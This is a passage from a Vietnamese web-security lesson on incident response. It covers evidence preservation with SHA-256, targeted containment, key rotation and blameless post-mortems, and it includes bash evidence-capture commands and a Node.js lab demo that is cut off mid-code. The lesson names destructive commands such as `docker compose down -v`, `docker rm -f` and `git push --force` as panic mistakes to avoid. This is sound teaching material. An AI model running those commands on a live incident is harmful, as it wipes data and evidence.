  <span class="lc-body"><span class="lc-title">NIST SP 800-61 Rev. 3 — Incident Response Recommendations</span><span class="lc-sub">The authoritative NIST guide for structuring incident preparation, containment, recovery, and post-incident improvement.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — A09 Security Logging and Alerting Failures</span><span class="lc-sub">Official OWASP Top 10:2025 specification explaining why logging, alerting, and timely incident response belong together.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">OWASP Secrets Management Cheat Sheet</span><span class="lc-sub">Practical engineering guidelines for secret inventories, safe rotation, and avoiding hardcoded or build-time credentials.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🪪</span>
  <span class="lc-body"><span class="lc-title">OWASP Session Management Cheat Sheet</span><span class="lc-sub">Reference rules for server-side session revocation, logout-all flows, and preventing stolen tokens from staying alive.</span></span>
</a>
<a class="link-card" href="https://sre.google/sre-book/postmortem-culture/" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Google SRE Book — Postmortem Culture: Learning from Failure</span><span class="lc-sub">The classic engineering guide on running blameless post-mortems that improve systems instead of scaring people into silence.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/crypto.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Node.js Official Docs — node:crypto</span><span class="lc-sub">Reference for SHA-256 evidence checksums, HMAC-SHA256 signing, and constant-time comparison with timingSafeEqual.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 9 · Bài 9.3 · Log, giám sát và xử lý sự cố</span>
<h2>30 phút đầu sau tiếng chuông báo động quyết định một lỗ rò có thành thảm hoạ hay không</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Bài 9.1</a> bạn đã biết cách ghi log có cấu trúc sạch sẽ, và ở <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Bài 9.2</a> bạn đã gắn luật phát hiện để báo động <code>CRITICAL</code> đánh thức bạn ngay khi có tấn công. Bây giờ là 2 giờ 14 phút sáng và điện thoại bạn vừa rung liên hồi. Lệnh đầu tiên bạn gõ là gì — và điều gì <strong>tuyệt đối không được làm</strong> khi đang hoảng? Bài này trang bị cho một đội nhỏ 1–5 người (chủ VPS tự vận hành, nhóm đồ án SWP391 hay đội backend khi đi thực tập OJT) một quy trình <strong>incident response (xử lý sự cố)</strong> thực chiến, bám theo chuẩn <strong>NIST SP 800-61</strong> và <strong>OWASP Top 10:2025</strong> (<code>A09:2025 Security Logging and Alerting Failures</code>). Học xong, bạn sẽ tự tay chạy 4 script Node.js cục bộ trên <code>127.0.0.1</code> để: lưu ảnh chụp bằng chứng kèm mã băm SHA-256 trước khi chạm vào máy chủ, thực hiện <strong>cách ly có mục tiêu (surgical containment)</strong> mà không làm sập các tính năng lành lặn, thực hành cả <strong>xoay khoá không gián đoạn (zero-downtime key rotation)</strong> bằng <code>kid</code> lẫn thu hồi phiên khẩn cấp, soạn <strong>thông báo sự cố</strong> an toàn không lộ bí mật nội bộ, và chạy quy trình <strong>rút kinh nghiệm không đổ lỗi (blameless post-mortem)</strong> biến một lần vấp thành rào chắn tự động vĩnh viễn.</p>

<h3>1. Tư duy xử lý sự cố cho đội 1–5 người: chữa cháy đúng thứ tự để không xoá dấu vết</h3>
<p>Hãy tưởng tượng một sự cố bảo mật đang xảy ra giống như <strong>đường ống nước dưới bồn rửa bát bị vỡ lúc 2 giờ sáng</strong>. Bạn không thể ngồi lấy giẻ lau khô nền nhà trong khi nước vẫn đang phun xối xả (ngồi sửa code cho đẹp trong khi kẻ tấn công vẫn cầm phiên đăng nhập sống và tải dữ liệu đi). Ngược lại, bạn cũng không đập tan cả tủ bếp rồi vứt đoạn ống vỡ đi trước khi kịp chụp ảnh hiện trường (hoảng loạn gõ ngay <code>docker compose down -v</code> hay khởi động lại VPS), vì không nhìn thấy chỗ nứt ở đâu thì 10 phút sau nước lại phun ngập phòng y hệt. Thứ tự đúng luôn bình tĩnh và máy móc: <strong>chụp ảnh hiện trường (giữ bằng chứng) &rarr; khoá van tổng (cách ly) &rarr; thay van hỏng và đổi chìa (xoay khoá &amp; vá tận gốc) &rarr; lau khô và báo hàng xóm bị ảnh hưởng (khôi phục &amp; thông báo) &rarr; lắp đồng hồ áp suất để không vỡ lần nữa (rút kinh nghiệm).</strong></p>
<p>Đặt mình vào tình huống rất thật khi bạn vận hành một hệ thống web Next.js + Express + PostgreSQL + Redis + nginx trong Docker trên một VPS, hoặc khi cả nhóm làm đồ án tốt nghiệp. Bạn không có trung tâm giám sát an ninh 24/7 (SOC — Security Operations Center) với hai chục chuyên viên. Cả đội chỉ có 2–3 lập trình viên trên Discord hay Slack. Khi chuông báo động kêu — hoặc một bạn trong nhóm nhắn khẩn <em>"chết rồi, 5 phút trước mình lỡ push tệp <code>.env</code> lên kho GitHub công khai"</em> — kẻ thù lớn nhất là <strong>sự hoảng loạn thiếu điều phối</strong>: người thì vội khởi động lại Docker làm bay sạch log container, người thì <code>git push --force</code> tưởng thế là hết lộ, còn mật khẩu CSDL thì không ai đổi và log truy cập thì không ai kiểm.</p>
<p><strong>Nếu bạn hoảng lên và gõ ngay <code>docker compose down -v</code> hoặc <code>reboot</code> VPS thì sao?</strong> Bạn mất trắng trạng thái tiến trình trong RAM, danh sách kết nối mạng đang mở, các tệp tạm kẻ xấu vừa thả trong lớp container và mọi dòng log chưa kịp đẩy ra ngoài máy chủ. Tệ hơn nữa, khởi động lại container <em>không hề</em> làm hết hạn khoá ký JWT bị lộ, <em>không hề</em> vá lỗ hổng IDOR và <em>không hề</em> đổi mật khẩu PostgreSQL — kẻ xấu chỉ việc kết nối lại sau 5 giây khi máy chủ vừa lên, còn bạn lúc này đã bị mù hoàn toàn vì tự tay xoá sạch dấu vết.</p>
<p>Để không hành động theo cảm tính, ngành bảo mật dùng vòng đời xử lý sự cố theo chuẩn <strong>NIST SP 800-61</strong> (mạch kinh điển: Chuẩn bị &rarr; Phát hiện &amp; Phân tích &rarr; Cách ly, Triệt căn &amp; Khôi phục &rarr; Hoạt động sau sự cố; bản Rev. 3 đã cập nhật căn chỉnh với khung NIST Cybersecurity Framework 2.0). Thu gọn cho đội lập trình 1–5 người, quy trình gói gọn trong 6 giai đoạn rõ ràng:</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Giai đoạn 1</span><span class="lz-t">Chuẩn bị (làm từ ngày bình thường)</span><span class="lz-d">Giữ sẵn <strong>secret inventory (danh mục bí mật)</strong> ghi mỗi khoá nằm đâu và cách xoay, một sổ tay 1 trang (<strong>runbook</strong>), log đẩy tách máy (<a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Bài 9.1</a>) và bản sao lưu đã diễn tập (<a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Bài 9.4</a>).</span></div>
<div class="lz-step"><span class="lz-k">Giai đoạn 2</span><span class="lz-t">Phát hiện &amp; phân loại (0–10 phút)</span><span class="lz-d">Xác nhận tấn công thật hay nhiễu (<a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Bài 9.2</a>), chốt mức độ nghiêm trọng (<code>SEV-1</code> tới <code>SEV-3</code> — xem bảng ngay dưới), và chỉ định một <strong>Incident Commander (người điều phối sự cố — IC)</strong> cầm checklist và phân việc để không ai giẫm chân nhau.</span></div>
<div class="lz-step"><span class="lz-k">Giai đoạn 3</span><span class="lz-t">Giữ bằng chứng &amp; cách ly (5–20 phút)</span><span class="lz-d">Xuất log và cất mã băm SHA-256 ra ngoài máy chủ <em>trước tiên</em>, rồi chặn thiệt hại với phạm vi hẹp nhất đủ hiệu quả (thu hồi phiên, chặn IP, tạm ngắt tuyến lỗi hoặc cô lập container).</span></div>
<div class="lz-step"><span class="lz-k">Giai đoạn 4</span><span class="lz-t">Xoay khoá &amp; triệt căn (Eradication)</span><span class="lz-d">Xoay mọi bí mật bị lộ hoặc có nguy cơ bị chạm tới (JWT, DB/Redis, cloud/API, SSH/CI), vá tận gốc lỗi code và dọn sạch tệp lạ hay tài khoản quản trị lạ.</span></div>
<div class="lz-step"><span class="lz-k">Giai đoạn 5</span><span class="lz-t">Khôi phục &amp; thông báo</span><span class="lz-d">Mở lại dịch vụ từ bản dựng sạch, theo dõi sát cảnh báo phòng kẻ xấu quay lại, và thông báo đúng sự thật tới người dùng bị ảnh hưởng (cùng bộ phận pháp lý nếu lộ dữ liệu cá nhân).</span></div>
<div class="lz-step"><span class="lz-k">Giai đoạn 6</span><span class="lz-t">Rút kinh nghiệm không đổ lỗi (48–72 giờ)</span><span class="lz-d">Ghi dòng thời gian UTC, hỏi 5 Whys để vá lỗ hổng hệ thống thay vì đổ lỗi cá nhân, và thêm test hồi quy tự động trên CI (<a href="/courses/web-security/learn?lessonSlug=sec-11-3-test">Bài 11.3</a>).</span></div>
</div>

<p><strong>Các mức <code>SEV-1</code>, <code>SEV-2</code>, <code>SEV-3</code> khác nhau thế nào?</strong> Trong Giai đoạn 2 (Phân loại), hãy dùng bảng 3 mức sau — đây cũng chính là logic trong hàm <code>classifyIncident</code> của Demo 3 ở phần sau:</p>
<table>
<thead>
<tr><th>Mức độ</th><th>Tiêu chí (khi nào xếp mức này)</th><th>Phản ứng ngay</th><th>Ví dụ thực tế</th></tr>
</thead>
<tbody>
<tr><td><code>SEV-1</code> (Khẩn cấp)</td><td>Dữ liệu người dùng/hệ thống <strong>đã bị rút ra ngoài</strong>, hoặc kẻ tấn công đang có quyền <strong>root máy chủ / truy cập CSDL</strong>.</td><td>Chỉ định IC và mở phòng tác chiến (War Room) trong 15 phút; giữ bằng chứng &amp; cách ly ngay; chuẩn bị thông báo người dùng và báo pháp lý nếu lộ dữ liệu cá nhân.</td><td>Phiên bị đánh cắp đã xuất 42 bản ghi khách hàng qua <code>/api/invoices/export</code>, hoặc kẻ xấu chiếm được shell trên VPS / quyền quản trị PostgreSQL.</td></tr>
<tr><td><code>SEV-2</code> (Nghiêm trọng)</td><td>Lỗ hổng đã bị khai thác <strong>hoặc</strong> lộ khoá/bí mật, nhưng <strong>chưa thấy dấu hiệu rút dữ liệu</strong>.</td><td>Chỉ định IC và mở War Room trong 30 phút; xoay khoá lộ ngay lập tức, cách ly tuyến lỗi và rà log xem dữ liệu có bị chạm tới chưa.</td><td>Thành viên lỡ push <code>.env</code> chứa <code>JWT_SECRET</code> lên repo GitHub công khai, hoặc lỗ hổng IDOR bị thử khai thác nhưng chưa thấy xuất dữ liệu hàng loạt.</td></tr>
<tr><td><code>SEV-3</code> (Thấp / Nhiễu vô hại)</td><td>Quét tự động vô hại hoặc thăm dò đã bị chặn — không khai thác được, không lộ khoá, không chạm dữ liệu.</td><td>Không cần mở War Room hay gửi thông báo người dùng; ghi nhận vào báo cáo an ninh hằng ngày và kiểm tra bộ chặn/rate limit vẫn hoạt động tốt.</td><td>Bot tự động quét <code>/.env</code> và <code>/wp-login.php</code>, toàn bộ request đều trả <code>404</code> hoặc bị chặn ngay ở lớp biên.</td></tr>
</tbody>
</table>

<div class="note-ct"><strong>Bài học từ các sự cố thật của một dự án sinh viên đang chạy production:</strong> Ba lần xử lý lỗi bảo mật có thật cho thấy từng bước của bài này xuất hiện ngay trong code hằng ngày ra sao:
<ul>
<li><strong>Lỗi thu hồi phiên đăng nhập (15/11/2026):</strong> Khi người dùng đổi/đặt lại mật khẩu (hoặc quản trị viên đổi vai trò), hệ thống đã tăng cột <code>roleVersion</code> trong CSDL — nhưng 4 tuyến REST (kể cả <code>/auth/refresh</code>) lại không hề so <code>roleVersion</code> trong JWT với CSDL! Kết quả là kẻ cầm token lộ vẫn gọi API bình thường và gia hạn token mới được tới 30 ngày. Bản vá đã gắn hàm kiểm tra chung trả <code>401 SESSION_REVOKED</code> vào cả 4 chỗ, bổ sung <code>POST /auth/logout-all</code> và viết test CSDL chứng minh token cũ chết thật sự.</li>
<li><strong>Xoay khoá build-time vs. runtime (02/07/2026):</strong> Một khoá API bên thứ ba (GIPHY) gắn thẳng ở bước build frontend qua <code>NEXT_PUBLIC_GIPHY_API_KEY</code> bị lộ ra trình duyệt và gặp lỗi 403 khi khoá dự phòng bị thu hồi. Khi chuyển lời gọi qua proxy ở backend dùng biến môi trường chạy lúc thực thi (runtime env), việc <strong>xoay khoá rút gọn thành khởi động lại container — không cần build lại cả frontend</strong>.</li>
<li><strong>Dọn dẹp hậu quả quá khứ sau khi vá code (14/11/2026):</strong> Sau khi vá hai luồng tải tệp ký sẵn R2 để hạ các tệp chủ động (HTML/SVG/JS/XML) về <code>application/octet-stream</code> và kiểm quyền sở hữu (<code>403 KEY_NOT_OWNED</code>), sổ sự cố ghi rất thẳng thắn rằng các tệp đã tải lên <em>trước ngày vá</em> vẫn còn nằm trên bucket với kiểu <code>Content-Type</code> cũ — nhắc chúng ta rằng bước <strong>triệt căn (eradication)</strong> phải rà soát cả dữ liệu cũ, không dừng ở việc merge Pull Request.</li>
</ul>
</div>

<h3>2. Góc kẻ xấu: những sự cố thật khi cách ly chậm, xoay khoá sót hoặc giấu thông báo</h3>
<p>Khi đột nhập thành công, kẻ tấn công thường trông chờ vào hai sai lầm rất con người: đội kỹ thuật <strong>xoay khoá sót một chìa phụ</strong> (giúp hắn quay lại dễ dàng vài tuần sau), hoặc lãnh đạo <strong>che giấu sự cố</strong> vì sợ mất mặt. Bốn vụ việc thật có nguồn công khai minh hoạ trọn vẹn bốn trụ cột của bài học này:</p>
<ul>
<li><strong>Uber (2016 — giấu sự cố và trả tiền bịt miệng):</strong> Kẻ tấn công lấy được thông tin truy cập lưu trong kho mã GitHub riêng tư của kỹ sư, từ đó tải dữ liệu của hàng chục triệu hành khách và tài xế trên đám mây. Thay vì thông báo kịp thời theo luật, lãnh đạo an ninh khi đó che giấu sự việc và trả tiền qua kênh săn lỗi (bug bounty) để kẻ tấn công xoá dữ liệu. Khi vụ việc vỡ lở năm 2017, Uber chịu án phạt nặng từ cơ quan quản lý và cựu giám đốc an ninh (CISO) sau đó bị kết án hình sự tại toà án liên bang Hoa Kỳ (2022–2023). <em>Bài học phòng thủ:</em> giấu sự cố luôn gây thiệt hại pháp lý và uy tín khủng khiếp hơn nhiều so với việc minh bạch sớm.</li>
<li><strong>GitHub / Heroku / Travis CI lộ OAuth token (tháng 4/2022):</strong> Kẻ tấn công chiếm được các mã uỷ quyền OAuth từ hệ thống tích hợp của Heroku và Travis CI, rồi dùng chúng tải mã nguồn từ kho GitHub riêng tư của nhiều tổ chức. GitHub, Heroku và npm lập tức phối hợp thu hồi hàng loạt OAuth token bị ảnh hưởng, gửi thông báo trực tiếp cho từng tổ chức liên quan và công bố dòng thời gian kỹ thuật công khai để các đội rà soát log truy cập và xoay mọi bí mật nằm trong kho mã. <em>Bài học phòng thủ:</em> khi một token tích hợp bị lộ, phải coi mọi kho mã hoặc bí mật mà token đó đọc được đều có nguy cơ lộ và xoay theo dây chuyền.</li>
<li><strong>CircleCI (tháng 1/2023 — xoay khoá toàn diện sau khi lộ phiên):</strong> Mã độc trên máy tính xách tay của một kỹ sư đã đánh cắp phiên đăng nhập có quyền sinh token production, làm lộ dữ liệu và khoá bí mật khách hàng lưu trên nền tảng CI. CircleCI lập tức phát cảnh báo khẩn đầu tháng 1/2023 khuyến nghị toàn bộ khách hàng xoay mọi bí mật từng lưu trên CircleCI (API token, khoá deploy SSH, thông tin OAuth) và công bố báo cáo phân tích nguyên nhân gốc minh bạch. <em>Bài học phòng thủ:</em> một đội nhỏ mất 30 phút hay mất 2 tuần để xoay khoá khi đối tác gặp nạn phụ thuộc hoàn toàn vào việc có sẵn <strong>danh mục bí mật</strong> từ trước hay không.</li>
<li><strong>Cloudflare (tháng 11/2023 — bị quay lại qua khoá chưa xoay hết sau vụ Okta):</strong> Sau một sự cố bảo mật trước đó tại nhà cung cấp định danh Okta, kẻ tấn công đã dùng một tài khoản dịch vụ và các token truy cập chưa được xoay triệt để để đăng nhập vào hệ thống Atlassian (Confluence/Jira) nội bộ của Cloudflare. Cloudflare phát hiện bất thường, cách ly hệ thống bị ảnh hưởng, tiến hành xoay hàng loạt hàng nghìn thông tin xác thực nội bộ, xác minh lưu lượng khách hàng trên mạng biên không bị tác động rồi công bố bài rút kinh nghiệm kỹ thuật chi tiết. <em>Bài học phòng thủ:</em> xoay khoá nửa vời (bỏ sót dù chỉ một service account hay một token cũ) chính là để mở sẵn cửa hậu cho lần đột nhập thứ hai.</li>
</ul>

<h3>3. Cách ly (Containment) và giữ bằng chứng: chặn chảy máu trước khi đụng vào hiện trường (Demo 1)</h3>
<p>Nguyên tắc vận hành số 1 của xử lý sự cố là <strong>giữ bằng chứng trước khi làm thay đổi trạng thái hệ thống, rồi cách ly với <em>phạm vi ảnh hưởng (blast radius</em> — số người dùng hoặc tính năng bị gián đoạn bởi thao tác chặn của bạn) nhỏ nhất đủ để chặn đứng cuộc tấn công</strong>. Nếu chỉ một tài khoản bị chiếm đang hút dữ liệu qua tuyến <code>/api/invoices/export</code>, bạn không cần rút phích điện cả VPS làm gián đoạn toàn bộ khách hàng đang dùng bình thường. Hãy hình dung cách ly như một chiếc thang 4 bậc — luôn chọn bậc thấp nhất chặn được hoàn toàn mối nguy, chỉ leo lên bậc cao hơn khi phạm vi xâm nhập rộng hơn:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Bậc 1 — Tài khoản &amp; Phiên</span><span class="lz-v">Khoá tài khoản bị xâm phạm (<code>locked = true</code>), tăng <code>sessionVersion</code> và xoá phiên trong Redis/CSDL. <em>Phạm vi ảnh hưởng:</em> đúng 1 tài khoản. Dùng cho chiếm đoạt tài khoản hoặc lạm dụng IDOR từ một user.</span></div>
<div class="lz-layer"><span class="lz-k">Bậc 2 — IP &amp; Công tắc ngắt tuyến (Kill-Switch)</span><span class="lz-v">Chặn IP/dải mạng tấn công ở Cloudflare hoặc <code>nginx</code>, đồng thời bật <strong>kill-switch</strong> (công tắc tắt/bật khẩn cấp ngay lúc chạy qua cờ tính năng trong Redis hoặc cấu hình, giúp ngắt riêng tuyến API lỗi trả <code>503</code> mà không phải tắt hay deploy lại cả ứng dụng). <em>Phạm vi ảnh hưởng:</em> 1 tính năng; trang chủ, đăng nhập và các tuyến khác vẫn chạy bình thường.</span></div>
<div class="lz-layer"><span class="lz-k">Bậc 3 — Cô lập container / mạng</span><span class="lz-v">Ngắt container nghi nhiễm khỏi mạng công khai (hoặc dừng container) nhưng giữ nguyên hệ thống tệp và log (<code>docker logs</code>, <code>docker diff</code>, <code>docker commit</code> thành ảnh điều tra) thay vì chạy <code>docker rm -f</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Bậc 4 — Chế độ bảo trì toàn hệ thống</span><span class="lz-v">Đổi cấu hình <code>nginx</code> trả trang tĩnh <code>503 Service Unavailable</code> và cắt quyền ghi vào PostgreSQL/Redis. Dùng ngay lập tức khi nghi ngờ chạy lệnh từ xa (RCE), bị chiếm CSDL hoặc mã độc tống tiền (<a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Bài 9.4</a>).</span></div>
</div>

<p><strong>Làm sao giữ bằng chứng sạch sẽ chỉ trong 60 giây?</strong> Trước khi khởi động lại bất kỳ thứ gì, hãy xuất log có cấu trúc (cả từ <code>nginx</code> lẫn ứng dụng) sang một thư mục bằng chứng riêng và tính <strong>mã băm mật mã SHA-256 (checksum — dấu vân tay số)</strong>. <strong>Lưu ý sống còn:</strong> SHA-256 chỉ phát hiện được sửa đổi khi <em>giá trị băm đối chiếu được cất ở nơi kẻ xâm nhập không thể ghi đè</em>. Nếu cả tệp log lẫn <code>SHA256SUMS.txt</code> vẫn nằm trên chính VPS bị chiếm (kể cả đã <code>chmod 444</code>, vì quyền root hoàn toàn mở lại được), kẻ xấu chỉ việc sửa log rồi tính lại mã băm là bước kiểm toàn vẹn vẫn báo đạt! Vì vậy hãy lập tức chép <code>SHA256SUMS.txt</code> (và gói bằng chứng) sang một máy sạch khác, dán mã băm vào kênh sự cố riêng tư, ký <code>SHA256SUMS.txt</code> bằng khoá nằm ngoài VPS, hoặc đẩy sang kho lưu bất biến <strong>WORM / Object Lock</strong> (xem mục <em>Chain of Custody &amp; Kho bằng chứng bất biến</em> ở Mục 8). Trên VPS chạy Docker, bộ lệnh chụp bằng chứng tối thiểu trông như sau (đoạn bash minh hoạ ngữ cảnh VPS, không chạy trong bài):</p>

<pre><code class="language-bash"><span class="tok-comment"># Lệnh chụp bằng chứng minh hoạ trên VPS Docker (không chạy trong bài)</span>
mkdir -p /var/evidence/INC-2026-1130-01
<span class="tok-comment"># 1. Chụp log container và thay đổi hệ thống tệp TRƯỚC KHI dừng hoặc khởi động lại</span>
docker logs --timestamps api-backend &gt; /var/evidence/INC-2026-1130-01/api-backend.log 2&gt;&amp;1
docker logs --timestamps nginx-edge  &gt; /var/evidence/INC-2026-1130-01/nginx-edge.log 2&gt;&amp;1
docker diff api-backend              &gt; /var/evidence/INC-2026-1130-01/api-fs-diff.txt
<span class="tok-comment"># 2. Tính mã băm SHA-256 cục bộ</span>
sha256sum /var/evidence/INC-2026-1130-01/* &gt; /var/evidence/INC-2026-1130-01/SHA256SUMS.txt
chmod 444 /var/evidence/INC-2026-1130-01/*
<span class="tok-comment"># 3. Chép gói bằng chứng + SHA256SUMS.txt RA KHỎI máy bị xâm nhập (hoặc tải lên bucket WORM/Object Lock,</span>
<span class="tok-comment">#    gửi mã băm vào kênh sự cố riêng tư, hoặc ký SHA256SUMS.txt bằng khoá ngoại tuyến)</span>
scp -r /var/evidence/INC-2026-1130-01 analyst@clean-forensics-host:/evidence/</code></pre>

<div class="callout warn"><strong>Quy tắc đạo đức &amp; an toàn cho toàn bộ demo trong bài:</strong> Mọi máy chủ thử và kịch bản mô phỏng dưới đây chỉ lắng nghe cục bộ trên <code>127.0.0.1</code> (máy của chính bạn) và tự tắt ngay trong khối <code>finally { server.close(); }</code>. Tuyệt đối không chạy kịch bản mô phỏng tấn công hay thử lại token lên bất kỳ hệ thống nào bạn không sở hữu hoặc không có giấy phép bằng văn bản.</div>

<div class="callout danger"><strong>Lưu ý giả lập trong phòng lab:</strong> Demo 1 dùng header <code>x-trusted-client-ip</code> thuần tuý để script cục bộ giả lập nhiều IP khác nhau từ <code>127.0.0.1</code>. Như đã học ở <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Bài 9.2</a>, trên production tuyệt đối không tin header IP do client tự gửi — chỉ đọc IP từ reverse proxy tin cậy (<code>nginx</code> / Cloudflare).</div>

<p>Bây giờ hãy chạy Demo 1 trên máy bạn và nhìn tận mắt ba việc xảy ra nối tiếp nhau: (1) kẻ xấu cầm phiên đánh cắp rút 250 dòng hoá đơn trong lúc người dùng bình thường đang xem hồ sơ; (2) ta chụp gói log NDJSON và tính mã băm SHA-256 — thấy rõ chỉ cần sửa 1 địa chỉ IP là kiểm tra toàn vẹn lập tức báo <code>false</code> (với điều kiện mã SHA-256 đối chiếu đã được cất ở nơi kẻ xấu không ghi đè được); và (3) ta thực hiện cách ly có mục tiêu (chặn IP + khoá tài khoản + tăng <code>sessionVersion</code> + bật công tắc ngắt <code>/api/invoices/export</code>), chứng minh kẻ xấu bị chặn sạch ngay cả khi đổi sang IP mới hay dùng một phiên <em>thứ hai</em> chưa bị xoá lẻ, còn người dùng lành mạnh vẫn nhận <code>200 OK</code> trên <code>/api/profile</code>.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-3-ung-pho/01-containment-and-evidence.mjs</span>
<span class="tok-comment">// Demo cục bộ trên 127.0.0.1:18594 — lưu ảnh chụp bằng chứng SHA-256 TRƯỚC,</span>
<span class="tok-comment">// rồi cách ly có mục tiêu (chặn IP, khoá tài khoản, bật công tắc ngắt tuyến)</span>
<span class="tok-comment">// mà không làm gián đoạn người dùng bình thường ở các tuyến lành mạnh.</span>
import http from 'node:http';
import crypto from 'node:crypto';

const PORT = 18594;

<span class="tok-comment">// Trạng thái ứng dụng giả lập trong RAM</span>
const USERS = {
  'u-victim': { email: 'linh@labflow.demo', locked: false, sessionVersion: 1 },
  'u-normal': { email: 'minh@labflow.demo', locked: false, sessionVersion: 1 },
};

const SESSIONS = new Map([
  ['sess-victim-stolen', { userId: 'u-victim', sv: 1 }],
  ['sess-victim-second-device', { userId: 'u-victim', sv: 1 }],
  ['sess-normal-legit', { userId: 'u-normal', sv: 1 }],
]);

<span class="tok-comment">// Công cụ cách ly (bật/tắt trong lúc xử lý sự cố)</span>
const blockedIps = new Set();
const featureFlags = {
  invoiceExportEnabled: true,
};

const auditLogs = [];
let seq = 0;

function logEvent(entry) {
  const record = {
    seq: ++seq,
    ts: &#96;2026-11-30T02:14:&#36;{String(seq).padStart(2, '0')}.000Z&#96;,
    ...entry,
  };
  auditLogs.push(record);
}

function captureEvidenceSnapshot(incidentId) {
  <span class="tok-comment">// Đóng gói log NDJSON TRƯỚC khi khởi động lại hay thay đổi trạng thái.</span>
  <span class="tok-comment">// Trên production, chép sha256 ra ngoài máy chủ (máy sạch, kênh sự cố, tệp đã ký hoặc kho WORM)</span>
  <span class="tok-comment">// để kẻ xấu trên máy bị xâm nhập không thể sửa log rồi tính lại mã băm.</span>
  const ndjson = auditLogs.map((r) =&gt; JSON.stringify(r)).join('&#92;n') + '&#92;n';
  const sha256 = crypto.createHash('sha256').update(ndjson, 'utf8').digest('hex');
  return {
    incidentId,
    capturedAt: '2026-11-30T02:15:00.000Z',
    recordCount: auditLogs.length,
    sha256,
    firstSeq: auditLogs[0]?.seq ?? null,
    lastSeq: auditLogs[auditLogs.length - 1]?.seq ?? null,
  };
}

function verifyEvidenceIntegrity(ndjson, expectedSha256) {
  const actual = crypto.createHash('sha256').update(ndjson, 'utf8').digest('hex');
  return actual === expectedSha256;
}

const server = http.createServer((req, res) =&gt; {
  <span class="tok-comment">// CHỈ GIẢ LẬP LAB: trên production không tin header IP từ client; đọc từ reverse proxy tin cậy (Bài 9.2).</span>
  const clientIp = req.headers['x-trusted-client-ip'] || req.socket.remoteAddress;
  const sessionToken = req.headers['x-session-token'] || '';
  const url = new URL(req.url, 'http://127.0.0.1');

  <span class="tok-comment">// Cách ly Bậc 2: chặn theo IP ở lớp biên</span>
  if (blockedIps.has(clientIp)) {
    logEvent({ ip: clientIp, path: url.pathname, status: 403, reason: 'IP_BLOCKED_CONTAINMENT' });
    res.writeHead(403, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: 'IP_BLOCKED_CONTAINMENT' }));
  }

  <span class="tok-comment">// Cách ly Bậc 2: công tắc ngắt riêng tuyến xuất dữ liệu (không sập cả ứng dụng)</span>
  if (url.pathname === '/api/invoices/export' &amp;&amp; !featureFlags.invoiceExportEnabled) {
    logEvent({ ip: clientIp, path: url.pathname, status: 503, reason: 'FEATURE_DISABLED_CONTAINMENT' });
    res.writeHead(503, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: 'FEATURE_DISABLED_CONTAINMENT' }));
  }

  <span class="tok-comment">// Cách ly Bậc 1: kiểm tra phiên + trạng thái khoá tài khoản</span>
  const sess = SESSIONS.get(sessionToken);
  if (!sess) {
    logEvent({ ip: clientIp, path: url.pathname, status: 401, reason: 'SESSION_INVALID_OR_REVOKED' });
    res.writeHead(401, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: 'SESSION_INVALID_OR_REVOKED' }));
  }

  const user = USERS[sess.userId];
  if (!user || user.locked || sess.sv !== user.sessionVersion) {
    logEvent({
      ip: clientIp,
      userId: sess.userId,
      path: url.pathname,
      status: 401,
      reason: 'ACCOUNT_CONTAINED_OR_REVOKED',
    });
    res.writeHead(401, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: 'ACCOUNT_CONTAINED_OR_REVOKED' }));
  }

  if (url.pathname === '/api/invoices/export') {
    logEvent({ ip: clientIp, userId: sess.userId, path: url.pathname, status: 200, exportedRows: 250 });
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ ok: true, exportedRows: 250 }));
  }

  if (url.pathname === '/api/profile') {
    logEvent({ ip: clientIp, userId: sess.userId, path: url.pathname, status: 200, action: 'profile_read' });
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ ok: true, email: user.email }));
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'NOT_FOUND' }));
});

async function callApi(path, { ip, token }) {
  const res = await fetch(&#96;http://127.0.0.1:&#36;{PORT}&#36;{path}&#96;, {
    headers: { 'x-trusted-client-ip': ip, 'x-session-token': token },
  });
  const body = await res.json();
  return { status: res.status, body };
}

async function runSimulation() {
  console.log('=== PHASE 1: Active incident BEFORE containment ===');
  const r1 = await callApi('/api/invoices/export', { ip: '198.51.100.66', token: 'sess-victim-stolen' });
  console.log('Attacker export (198.51.100.66) -&gt;', r1.status, JSON.stringify(r1.body));
  const r2 = await callApi('/api/profile', { ip: '203.0.113.20', token: 'sess-normal-legit' });
  console.log('Normal user profile (203.0.113.20) -&gt;', r2.status, JSON.stringify(r2.body));

  console.log('&#92;n=== PHASE 2: Preserve evidence snapshot BEFORE changing state ===');
  const rawBundle = auditLogs.map((r) =&gt; JSON.stringify(r)).join('&#92;n') + '&#92;n';
